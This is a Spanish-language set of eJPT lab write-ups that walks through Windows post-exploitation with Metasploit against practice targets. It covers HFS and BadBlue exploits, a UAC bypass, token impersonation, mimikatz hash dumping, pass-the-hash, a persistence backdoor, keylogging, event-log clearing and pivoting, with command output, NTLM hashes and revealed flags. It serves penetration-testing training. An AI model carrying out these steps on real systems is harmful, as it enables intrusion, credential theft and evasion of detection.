---
title: "Post-Explotación en Windows - MSF"
aliases:
  - "Win Post Exploitation - MSF"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/metasploit
  - tipo/lab
lang: es
---

# 🔬 Post-Explotación en Windows - MSF

[Inicio](../../../README.md) › [eJPT](../../README.md) › [2. Pentesting de Host y Red](../README.md) › [The Metasploit Framework](../3-metasploit.md)

## Lab 1 - HTTP/HFS

> [!example] 🔬 Mismo laboratorio que [Explotación de HFS](hfs-msf-exp.md)
> - IP objetivo: `10.2.16.114`
> - Módulo **`post/multi/manage/shell_to_meterpreter`** de Metasploit

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.16.114
setg RHOST 10.2.16.114
workspace -a Windows_PostExp
```

- Realizar un escaneo con `nmap` directamente dentro de MSF

```bash
db_nmap -sV 10.2.16.114
```

```bash
80/tcp    open  http 		 HttpFileServer httpd 2.3
135/tcp   open  msrpc		 Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3389/tcp  open  ssl/ms-wbt-server?
49152/tcp open  msrpc 		 Microsoft Windows RPC
49153/tcp open  msrpc		 Microsoft Windows RPC
49154/tcp open  msrpc		 Microsoft Windows RPC
49155/tcp open  msrpc		 Microsoft Windows RPC
49165/tcp open  msrpc		 Microsoft Windows RPC
```

```bash
search type:exploit name:rejetto
use exploit/windows/http/rejetto_hfs_exec
options
run
```

- En la nueva sesión de `Meterpreter`, enumerar el objetivo Windows

### Algunos comandos

```bash
sysinfo
    Computer        : WIN-OMCNBKR66MN
    OS              : Windows 2012 R2 (6.3 Build 9600).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x86/windows

getuid
	Server username: WIN-OMCNBKR66MN\Administrator
```

```bash
help
# Check Windows Meterpreter commands
```

```bash
screenshot
```

```bash
getsystem
	...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

getuid
	Server username: NT AUTHORITY\SYSTEM
```

```bash
hashdump
# Probably not working
```

```bash
show_mount
    Mounts / Drives
    ===============
    Name  Type   Size (Total)  Size (Free)  Mapped to
    ----  ----   ------------  -----------  ---------
    C:\   fixed   29.66 GiB      8.48 GiB   

    Total mounts/drives: 1
```

```bash
ps
migrate 2356
# explorer.exe

sysinfo
# Meterpreter: x64/windows
```

```bash
cd C:\\
cat flag.txt
	f74c8347798f4082daf4b4570dba094a
```

### Tareas de Post-Explotación

```bash
background
sessions
	1 meterpreter x64/windows WIN-OMCNBKR66MN\Administrator @ WIN-OMCNBKR66MN 10.10.24.4:4444 -> 10.2.16.114:49508 (10.2.16.114)
```

- Migración de arquitectura

```bash
search migrate
use post/windows/manage/migrate
info
# Description:
#   This module will migrate a Meterpreter session from one process to 
#   another. A given process PID to migrate to or the module can spawn 
#   one and migrate to that newly spawned process.
set SESSION 1
run

# It will not migrate if it's already a x64 process  
```

- Migración, por ejemplo, desde un servicio `x86`

```bash
use post/windows/manage/archmigrate
set SESSION 1
run
```

![Metasploit - post/windows/manage/archmigrate](assets/image-20230419192913558.png)

- Enumerar los privilegios del usuario actual

```bash
search win_privs
use post/windows/gather/win_privs
set SESSION 1
run
```

![Metasploit - post/windows/gather/win_privs](assets/image-20230419190226958.png)

- Comprobar usuarios conectados actualmente y de forma reciente

```bash
search enum_logged_on
use post/windows/gather/enum_logged_on_users
set SESSION 1
run
```

![Metasploit - post/windows/gather/enum_logged_on_users](assets/image-20230419190413332.png)

- Determinar si el sistema es una VM

```bash
search checkvm
use post/windows/gather/checkvm
set SESSION 1
run
```

![Metasploit - post/windows/gather/checkvm](assets/image-20230419190604843.png)

- Enumerar programas instalados

```bash
search enum_applications
use post/windows/gather/enum_applications
set SESSION 1
run
```

> [!note] 📌 Nota
> *La versión de las aplicaciones es información muy valiosa: puede conducir a una vulnerabilidad de escalada de privilegios.*

![Metasploit - post/windows/gather/enum_applications](assets/image-20230419193116768.png)

```bash
loot
```

- La carpeta `/root/.msf4/loot/` puede resultar muy útil.

![loot](assets/image-20230419193441633.png)

- Comprobar antivirus

```bash
search type:post platform:windows enum_av
use post/windows/gather/enum_av_excluded
# Description:
#   This module will enumerate the file, directory, process and 
#   extension-based exclusions from supported AV products, which 
#   currently includes Microsoft Defender, Microsoft Security 
#   Essentials/Antimalware, and Symantec Endpoint Protection.
set SESSION 1
run
```

![Metasploit - post/windows/gather/enum_av_excluded](assets/image-20230419193758562.png)

- Enumerar equipos del dominio

```bash
search enum_computers
use post/windows/gather/enum_computers
set SESSION 1
run
```

![Metasploit - post/windows/gather/enum_computers](assets/image-20230419193926918.png)

- Enumerar parches instalados

```bash
search enum_patches
use post/windows/gather/enum_patches
# Description:
#   This module will attempt to enumerate which patches are applied to a 
#   windows system based on the result of the WMI query: SELECT HotFixID 
#   FROM Win32_QuickFixEngineering

# A KB list can be specified

set SESSION 1
run

# If this doesn't work, migrate to a "NT AUTHORITY\SYSTEM" user service
```

![Metasploit - post/windows/gather/enum_patches](assets/image-20230419194323490.png)

- Enumerar recursos compartidos (*shares*)

```bash
search enum_shares
use post/windows/gather/enum_shares
set SESSION 1
run
```

![Metasploit - post/windows/gather/enum_shares](assets/image-20230419194507578.png)

- Comprobar si RDP está habilitado

```bash
search rdp platform:windows
use post/windows/manage/enable_rdp
set SESSION 1
run
```

![Metasploit - post/windows/manage/enable_rdp](assets/image-20230419194637948.png)

------

## Lab 2 - UAC Bypass

> [!example] 🔬 [UAC Bypass: Memory Injection (Metasploit)](https://attackdefense.com/challengedetailsnoauth?cid=2210)
> - IP objetivo: `10.2.18.116`
> - Módulo [**`Windows Escalate UAC Protection Bypass (In Memory Injection)`**](https://www.rapid7.com/db/modules/exploit/windows/local/bypassuac_injection/) de Metasploit
>   - *Este módulo evade el UAC de Windows aprovechando un certificado de editor de confianza mediante process injection. Lanza una segunda shell con la marca UAC desactivada. Utiliza la técnica de Reflective DLL Injection para escribir únicamente el binario DLL del payload en lugar de tres binarios separados como en la técnica estándar. No obstante, requiere seleccionar la arquitectura correcta (usar x64 también en sistemas SYSWOW64). Si se especifica EXE::Custom, la DLL debe invocar ExitProcess() tras iniciar el payload en un proceso separado.*

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.18.116
setg RHOST 10.2.18.116
workspace -a UAC_Bypass
```

- Realizar un escaneo con `nmap` directamente dentro de MSF

```bash
db_nmap -sV 10.2.18.116
```

```bash
80/tcp    open  http 		 HttpFileServer httpd 2.3
135/tcp   open  msrpc		 Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3389/tcp  open  ssl/ms-wbt-server?
49152/tcp open  msrpc 		 Microsoft Windows RPC
49153/tcp open  msrpc 		 Microsoft Windows RPC
49154/tcp open  msrpc 		 Microsoft Windows RPC
49155/tcp open  msrpc 		 Microsoft Windows RPC
49163/tcp open  msrpc 		 Microsoft Windows RPC
49175/tcp open  msrpc 		 Microsoft Windows RPC
```

### Explotación / Meterpreter x64

```bash
search type:exploit name:rejetto
use exploit/windows/http/rejetto_hfs_exec
options
set payload windows/x64/meterpreter/reverse_tcp
run
```

```bash
sysinfo
    Computer        : VICTIM
    OS              : Windows 2012 R2 (6.3 Build 9600).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 2
    Meterpreter     : x64/windows
```

### Escalada de Privilegios

```bash
getuid
	Server username: VICTIM\admin
	
getsystem
# gesystem fails

getprivs
    Enabled Process Privileges
    ==========================
    Name
    ----
    SeChangeNotifyPrivilege
    SeIncreaseWorkingSetPrivilege
    SeShutdownPrivilege
    SeTimeZonePrivilege
    SeUndockPrivilege
# "admin" user my be part of the Administrators group
```

```bash
shell
```

- En el `cmd` del objetivo Windows

```bash
net users
	admin Administrator Guest

net localgroup administrators
    Members
    -------------
    admin
    Administrator
# Yes, "admin" is part of the Administrators group
# but doesn't have administrative privileges through the Meterpreter session
exit
```

#### Bypass UAC

```bash
background
sessions
	2 meterpreter x64/windows VICTIM\admin @ VICTIM 10.10.24.6:4444 -> 10.2.18.116:49219 (10.2.18.116)
```

```bash
search bypassuac
use exploit/windows/local/bypassuac_injection
set payload windows/x64/meterpreter/reverse_tcp
set SESSION 2
set LPORT 5533
run
```

```bash
[*] Started reverse TCP handler on 10.10.24.6:5533 
[+] Windows 2012 R2 (6.3 Build 9600). may be vulnerable.
[*] UAC is Enabled, checking level...
[+] Part of Administrators group! Continuing...
[+] UAC is set to Default
[+] BypassUAC can bypass this setting, continuing...
[-] Exploit aborted due to failure: bad-config: x86 Target Selected for x64 System
[*] Exploit completed, but no session was created.
```

- Seleccionar el *target* correcto: `x64`

```bash
set TARGET Windows\ x64
run
```

![Metasploit - exploit/windows/local/bypassuac_injection](assets/image-20230419201340464.png)

- Ahora el comando **`getsystem`** debería funcionar

```bash
getsystem
```

![](assets/image-20230419201434045.png)

### Volcado de Hashes

```bash
hashdump
```

```bash
admin:1012:aad3b435b51404eeaad3b435b51404ee:4d6583ed4cef81c2f2ac3c88fc5f3da6:::
Administrator:500:aad3b435b51404eeaad3b435b51404ee:f168d9f8e6c5b893b8c4dfa202228235:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

> [!success]- Revelar Flag - El hash NTLM de Administrator es: 🚩
> `f168d9f8e6c5b893b8c4dfa202228235`

------

## Lab 3 - Token Impersonation

> [!example] 🔬 [Privilege Escalation: Impersonate](https://attackdefense.com/challengedetails?cid=2353)
> - IP objetivo: `10.2.16.163`
> - Consultar el [🔬 laboratorio de Access Token aquí](../1-system-attack/windows-attacks/accesstoken.md), donde ya se cubrió la herramienta Incognito
> - Módulo integrado **Token Impersonation with Incognito** de Meterpreter en Metasploit
> - [Access Token Impersonation - Descripción](../1-system-attack/windows-attacks.md#suplantación-de-tokens-de-acceso-access-token-impersonation)

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.16.163
setg RHOST 10.2.16.163
workspace -a Impersonate
db_nmap -sV 10.2.16.163
```

```bash
80/tcp   open  http          HttpFileServer httpd 2.3
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
```

### Explotación / Meterpreter x64

```bash
search type:exploit name:rejetto
use exploit/windows/http/rejetto_hfs_exec
options
set payload windows/x64/meterpreter/reverse_tcp
run
```

```bash
getuid
	Server username: NT AUTHORITY\LOCAL SERVICE
	
getprivs
    Enabled Process Privileges
    ==========================
    Name
    ----
    SeAssignPrimaryTokenPrivilege
    SeAuditPrivilege
    SeChangeNotifyPrivilege
    SeCreateGlobalPrivilege
    SeImpersonatePrivilege # Token Impersonation can be performed
    SeIncreaseQuotaPrivilege
    SeIncreaseWorkingSetPrivilege
    SeSystemtimePrivilege
    SeTimeZonePrivilege

hashdump # try to check if the user have sufficient privileges
```

### Escalada de Privilegios

#### [Incognito](https://www.offsec.com/metasploit-unleashed/fun-incognito/)

```bash
load incognito
```

```bash
list_tokens -u

    Delegation Tokens Available
    ========================================
    ATTACKDEFENSE\Administrator
    NT AUTHORITY\LOCAL SERVICE

    Impersonation Tokens Available
    ========================================
    No tokens available
```

- El *access token* de la cuenta `ATTACKDEFENSE\Administrator` proporciona privilegios elevados

```bash
impersonate_token "ATTACKDEFENSE\Administrator"

getuid
	Server username: ATTACKDEFENSE\Administrator

ps
migrate 3548
# explorer.exe

hashdump
```

```bash
Administrator:500:aad3b435b51404eeaad3b435b51404ee:5c4d59391f656d5958dab124ffeabc20:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
student:1008:aad3b435b51404eeaad3b435b51404ee:bd4ca1fbe028f3c5066467a7f6a73b0b:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:58f8e0214224aebc2c5f82fb7cb47ca1:::
```

```bash
cd C:\\Users\\Administrator\\Desktop\\
dir
cat flag.txt
	x28c832a39730b7d46d6c38f1ea18e12
```

------

## Lab 4 - Volcado de Hashes con Mimikatz

> [!example] 🔬 [Windows: Meterpreter: Kiwi Extension](https://attackdefense.com/challengedetails?cid=2340)
> - IP objetivo: `10.2.17.39`
> - Consultar el [🔬 Lab 2 - Mimikatz aquí](../1-system-attack/windows-attacks/creds-dump.md#lab-2-mimikatz) con la descripción completa de los comandos

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.17.39
setg RHOST 10.2.17.39
workspace -a Mimikatz
db_nmap -sV 10.2.17.39
```

```bash
80/tcp   open  http          BadBlue httpd 2.7
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
```

### Explotación

```bash
search badblue 2.7
use exploit/windows/http/badblue_passthru
set TARGET BadBlue\ EE\ 2.7\ Universal
run
```

```bash
sysinfo
    Computer        : ATTACKDEFENSE
    OS              : Windows 2016+ (10.0 Build 17763).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x86/windows

getuid
	Server username: ATTACKDEFENSE\Administrator
```

### Volcado de Hashes - Kiwi

```bash
pgrep lsass
migrate 776

# Meterpreter: x64/windows
```

```bash
load kiwi
```

```bash
creds_all
lsa_dump_sam
lsa_dump_secrets
```

### Volcado de Hashes - Mimikatz.exe

```bash
cd C:\\
mkdir Temp
cd Temp
upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe
shell
```

- Ejecutar `mimikatz.exe`

```bash
mimikatz.exe
privilege::debug
	Privilege '20' OK
# I have the required privileges for hash extraction from memory
```

- Volcar la caché del proceso `lsass`

```bash
lsadump::sam
lsadump::secrets
sekurlsa::logonPasswords
```

------

## Lab 5 - Pass-the-Hash con PsExec

> [!example] 🔬 [Windows: Meterpreter: Kiwi Extension](https://attackdefense.com/challengedetails?cid=2340) - mismo laboratorio que el Lab 4
> - IP objetivo: `10.2.28.123`
> - Consultar el [🔬 Lab 3 - Pass-the-hash aquí](../1-system-attack/windows-attacks/creds-dump.md#lab-3-pass-the-hash) para la descripción completa
> - Módulo **PsExec** de Metasploit

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.28.123
setg RHOST 10.2.28.123
workspace -a PsExec
db_nmap -sV 10.2.28.123
```

```bash
80/tcp   open  http          BadBlue httpd 2.7
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
```

### Explotación

```bash
use exploit/windows/http/badblue_passthru
set TARGET BadBlue\ EE\ 2.7\ Universal
run
```

```bash
sysinfo
    Computer        : ATTACKDEFENSE
    OS              : Windows 2016+ (10.0 Build 17763).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x86/windows

getuid
	Server username: ATTACKDEFENSE\Administrator
```

### Escalada de Privilegios

```bash
pgrep lsass
migrate 780
getuid
	Server username: NT AUTHORITY\SYSTEM
```

### [Pass-the-hash - PSExec](https://www.offsec.com/metasploit-unleashed/psexec-pass-hash/)

```bash
hashdump
```

```bash
Administrator:500:aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
student:1008:aad3b435b51404eeaad3b435b51404ee:bd4ca1fbe028f3c5066467a7f6a73b0b:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:58f8e0214224aebc2c5f82fb7cb47ca1:::
```

- **Usar PSExec para autenticarse con el usuario `Administrator` y sus hashes de contraseña**

```bash
exit
search psexec
use exploit/windows/smb/psexec
options
set payload windows/x64/meterpreter/reverse_tcp
set SMBUser Administrator
set SMBPass aad3b435b51404eeaad3b435b51404ee:e3c61a68f1b89ee6c8ba9507378dc88d
exploit
```

```bash
getuid
	Server username: NT AUTHORITY\SYSTEM

sysinfo
    Computer        : ATTACKDEFENSE
    OS              : Windows 2016+ (10.0 Build 17763).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x64/windows
```

------

## Lab 6 - Persistencia

> [!example] 🔬 [Maintaining Access: Persistence Service](https://attackdefense.com/challengedetails?cid=2140)
> - IP objetivo: `10.2.20.185`
> - Módulos de **persistencia** de Metasploit

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.20.185
setg RHOST 10.2.20.185
workspace -a Persistence
db_nmap -sV 10.2.20.185
```

```bash
80/tcp    open  http 		 HttpFileServer httpd 2.3
135/tcp   open  msrpc		 Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3389/tcp  open  ssl/ms-wbt-server?
49152/tcp open  msrpc 		 Microsoft Windows RPC
49153/tcp open  msrpc 		 Microsoft Windows RPC
49154/tcp open  msrpc 		 Microsoft Windows RPC
49155/tcp open  msrpc 		 Microsoft Windows RPC
49156/tcp open  msrpc 		 Microsoft Windows RPC
```

### Explotación

```bash
search type:exploit name:rejetto
use exploit/windows/http/rejetto_hfs_exec
options
set payload windows/x64/meterpreter/reverse_tcp
run
```

```bash
sysinfo
    Computer        : WIN-OMCNBKR66MN
    OS              : Windows 2012 R2 (6.3 Build 9600).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x64/windows

getuid
	Server username: WIN-OMCNBKR66MN\Administrator
```

### Persistencia

> [!warning] ❗ Advertencia
> Para establecer persistencia se requieren privilegios administrativos.

```bash
background
search platform:windows persistence
use exploit/windows/local/persistence_service
info
# Description:
#   This Module will generate and upload an executable to a remote host, 
#   next will make it a persistent service. It will create a new service 
#   which will start the payload whenever the service is running. Admin 
#   or system privilege is required.
set payload windows/meterpreter/reverse_tcp
set SESSION 1
run
```

- Acceso persistente establecido correctamente. Una vez instalada la *backdoor* persistente, seguirá ejecutándose (incluso tras reinicios) como un servicio, y un `multi/handler` a la escucha recibirá la conexión procedente de dicho servicio.

![Metasploit - exploit/windows/local/persistence_service](assets/image-20230419223324328.png)

```bash
exit

# Kill all sessions
sessions -K
sessions
	# No active sessions.
```

- Recuperar el acceso al sistema

```bash
use multi/handler
options
# Set the options as specified for the PERSISTENCE_SERVICE Exploit
set payload windows/meterpreter/reverse_tcp
set LHOST eth1
set LPORT 4444
run
```

------

## Lab 7 - [Habilitar RDP](https://www.offsec.com/metasploit-unleashed/enabling-remote-desktop/)

> [!example] 🔬 [Windows: Enabling Remote Desktop](https://attackdefense.com/challengedetails?cid=1958)
> - IP objetivo: `10.2.21.205`
> - Habilitar **RDP** en la máquina objetivo en el puerto **`3389`**

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.21.205
setg RHOST 10.2.21.205
workspace -a RDP
db_nmap -sV 10.2.21.205
```

```bash
80/tcp    open  http         BadBlue httpd 2.7
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49156/tcp open  msrpc        Microsoft Windows RPC
49175/tcp open  msrpc        Microsoft Windows RPC

# RDP 3389 is disabled
```

### Explotación

```bash
use exploit/windows/http/badblue_passthru
run
```

```bash
sysinfo
    Computer        : WIN-OMCNBKR66MN
    OS              : Windows 2012 R2 (6.3 Build 9600).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 0
    Meterpreter     : x86/windows

getuid
	Server username: NT AUTHORITY\SYSTEM

background
```

### Habilitar RDP

```bash
search enable_rdp
use post/windows/manage/enable_rdp
options
sessions
set SESSION 1
run
```

![Metasploit - post/windows/manage/enable_rdp](assets/image-20230419225404062.png)

```bash
# Verify port 3389 is open
db_nmap -p 3389 10.2.21.205
```

```bash
3389/tcp open  ms-wbt-server
```

- Para acceder por RDP se necesitan credenciales de inicio de sesión

```bash
sessions
sessions 1
shell
net users
	Administrator Guest
```

- Cambiar la contraseña del usuario `Administrator` (no recomendado en un entorno real)

> [!note] 📌 Nota
> *Durante un pentest estándar, crea otra cuenta de usuario, añádela al grupo Administrators y utiliza esa cuenta.*

```bash
net user administrator p4ssword_12344321
exit
```

Las credenciales válidas ahora son: `administrator`:`p4ssword_12344321`

- En una nueva pestaña de terminal

```bash
xfreerdp /u:administrator /p:p4ssword_12344321 /v:10.2.21.205
```

![xfreerdp](assets/image-20230419230109945.png)

> [!success]- Revelar Flag 🚩
> `763e1c86da26c66e86a8537fd343280d`
>
> ![](assets/image-20230419230158125.png)

------

## Lab 8 - Keylogging

> [!example] 🔬 [Windows: File and Keylogging](https://attackdefense.com/challengedetails?cid=1955)
> - IP objetivo: `10.2.24.165`
> - **Keystroke sniffer** de Metasploit

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.24.165
setg RHOST 10.2.24.165
workspace -a Keylogging
db_nmap -sV 10.2.24.165
```

### Explotación

```bash
use exploit/windows/http/badblue_passthru
run
```

```bash
sysinfo
    Computer        : WIN-OMCNBKR66MN
    OS              : Windows 2012 R2 (6.3 Build 9600).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x86/windows
getuid
	Server username: WIN-OMCNBKR66MN\Administrator
```

```
shell
cd /
type flag.txt
```

> [!success]- Revelar Flag 🚩
> `70a569da306697d64fc6c19afea37d94`
>
> ![](assets/image-20230419232437031.png)

### Keylogging

```bash
pgrep explorer
migrate 2420
help

# Stdapi: User interface Commands
===============================
    Command        Description
    -------        -----------
    enumdesktops   List all accessible desktops and window stations
    getdesktop     Get the current meterpreter desktop
    idletime       Returns the number of seconds the remote user has been idle
    keyboard_send  Send keystrokes
    keyevent       Send key events
    keyscan_dump   Dump the keystroke buffer
    keyscan_start  Start capturing keystrokes
    keyscan_stop   Stop capturing keystrokes
    mouse          Send mouse events
    screenshare    Watch the remote user's desktop in real time
    screenshot     Grab a screenshot of the interactive desktop
    setdesktop     Change the meterpreters current desktop
    uictl          Control some of the user interface components
```

- Abrir una sesión de `Notepad` en la máquina objetivo.
- En la máquina atacante, iniciar la captura de pulsaciones de teclas

```bash
keyscan_start
	Starting the keystroke sniffer ...
```

- Introducir texto en la máquina objetivo
- De vuelta en la máquina atacante, volcar los datos capturados

```bash
keyscan_dump
```

![keyscan_dump](assets/image-20230419231942667.png)

- Detener el *sniffer*

```bash
keyscan_stop
```

------

## Lab 9 - Borrado de Event Logs

> [!example] 🔬 Mismo laboratorio que el Lab 8 - [Windows: File and Keylogging](https://attackdefense.com/challengedetails?cid=1955)
> - IP objetivo: `10.2.26.66`
> - Opción **`clearev`** de `Meterpreter` en Metasploit

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
setg RHOSTS 10.2.26.66
setg RHOST 10.2.26.66
workspace -a Clearenv
db_nmap -sV 10.2.26.66
```

### Explotación

```bash
use exploit/windows/http/badblue_passthru
run
```

```bash
sysinfo
    Computer        : WIN-OMCNBKR66MN
    OS              : Windows 2012 R2 (6.3 Build 9600).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x86/windows

getuid
	Server username: WIN-OMCNBKR66MN\Administrator
```

### Borrado de Event Logs en Windows

> [!warning] ❗ Advertencia
> *Se requieren privilegios elevados para limpiar los Event Logs.*

- Desde la sesión de `Meterpreter`, limpiar los registros de eventos

```bash
clearev
```

![](assets/image-20230419233932312.png)

> [!note] 📌 Nota
> Los archivos o ejecutables utilizados durante la explotación también deben eliminarse.

------

## Lab 10 - [Pivoting](https://www.offsec.com/metasploit-unleashed/pivoting/)

> [!example] 🔬 [Pivoting](https://attackdefense.com/challengedetails?cid=2332)
> - IP del Target 1: `10.2.30.252`
> - IP del Target 2: `10.2.21.166`
> - Técnica de **pivoting** mediante una *ruta de red* hacia la subred de la red interna

```bash
ping 10.2.30.252
    PING 10.2.30.252 (10.2.30.252) 56(84) bytes of data.
    64 bytes from 10.2.30.252: icmp_seq=1 ttl=125 time=2.25 ms
    64 bytes from 10.2.30.252: icmp_seq=2 ttl=125 time=1.99 ms

ping 10.2.21.166
	PING 10.2.21.166 (10.2.21.166) 56(84) bytes of data.
# No response from target2
```

```bash
service postgresql start && msfconsole -q
```

```bash
db_status
workspace -a Pivoting
db_nmap -sV 10.2.30.252
```

### Explotación

```bash
search type:exploit name:rejetto
use exploit/windows/http/rejetto_hfs_exec
options
set RHOSTS 10.2.30.252
run
```

```bash
sysinfo
    Computer        : WIN-OMCNBKR66MN
    OS              : Windows 2012 R2 (6.3 Build 9600).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x86/windows

getuid
	Server username: WIN-OMCNBKR66MN\Administrator

ipconfig
    Interface  1
    ============
    Name         : Software Loopback Interface 1
    Hardware MAC : 00:00:00:00:00:00
    MTU          : 4294967295
    IPv4 Address : 127.0.0.1
    IPv4 Netmask : 255.0.0.0
    IPv6 Address : ::1
    IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff:ffff:ffff

    Interface 12
    ============
    Name         : AWS PV Network Device #0
    Hardware MAC : 02:2a:6e:86:47:fc
    MTU          : 9001
    IPv4 Address : 10.2.30.252 #
    IPv4 Netmask : 255.255.240.0
    IPv6 Address : fe80::9c0b:f00a:d8b4:f04f
    IPv6 Netmask : ffff:ffff:ffff:ffff::

    Interface 24
    ============
    Name         : Microsoft ISATAP Adapter #2
    Hardware MAC : 00:00:00:00:00:00
    MTU          : 1280
    IPv6 Address : fe80::5efe:a02:1efc
    IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff:ffff:ffff
```

- El Target 2 está en la misma subred que el Target 1: **`10.2.16.0/20`** (observar la Interface 12)
  - `10.2.16.0/20` = desde `10.2.16.1` hasta `10.2.31.254`

### Pivoting

- Desde la máquina atacante se necesita una ruta a través del Target 1 (`10.2.30.0/20`) para ejecutar módulos de MSF contra el Target 2

```bash
run autoroute -s 10.2.30.0/20
```

![run autoroute -s 10.2.30.0/20](assets/image-20230420000244119.png)

- Ahora la subred `10.2.30.0/20` es accesible desde `MSFconsole`

```bash
background
sessions -n target-1 -i 1
```

- Escanear puertos abiertos en el Target 2 (`10.2.21.166`)

```bash
search portscan
use auxiliary/scanner/portscan/tcp
set RHOSTS 10.2.21.166
set PORTS 1-100
run
```

![](assets/image-20230420000616301.png)

> [!note] 📌 Nota
> La ruta solo aplica dentro de `MSFconsole`, no fuera de ella.

#### Port Forwarding

- Para realizar un escaneo de `nmap` sobre el Target 2 es necesario configurar *port forwarding*.
  - Por ejemplo, reenviar el puerto remoto `80` a un puerto local de la máquina atacante, lo que permitirá enumerar la versión del servicio del Target 2.

```bash
sessions 1
```

```bash
portfwd add -l 1234 -p 80 -r 10.2.21.166
	[*] Local TCP relay created: :1234 <-> 10.2.21.166:80

background
```

```bash
db_nmap -sS -sV -p 1234 localhost
```

![](assets/image-20230420001155244.png)

![http://localhost:1234/](assets/image-20230420001255894.png)

```bash
search badblue
use exploit/windows/http/badblue_passthru
set payload windows/meterpreter/bind_tcp
set RHOSTS 10.2.21.166
set LPORT 4433
run
```

![Target2 explotado](assets/image-20230420001636051.png)

```bash
sysinfo
    Computer        : ATTACKDEFENSE
    OS              : Windows 2016+ (10.0 Build 17763).
    Architecture    : x64
    System Language : en_US
    Domain          : WORKGROUP
    Logged On Users : 1
    Meterpreter     : x86/windows

getuid
	Server username: ATTACKDEFENSE\Administrator
```

```bash
background
sessions -n target-2 -i 2
```

![](assets/image-20230420001830582.png)

```
sessions 2
shell
cd /
type flag.txt
```

> [!success]- Revelar Flag 🚩
> `c46d12f28d87ae0b92b05ebd9fb8e817`
>
> ![](assets/image-20230420002127157.png)

------
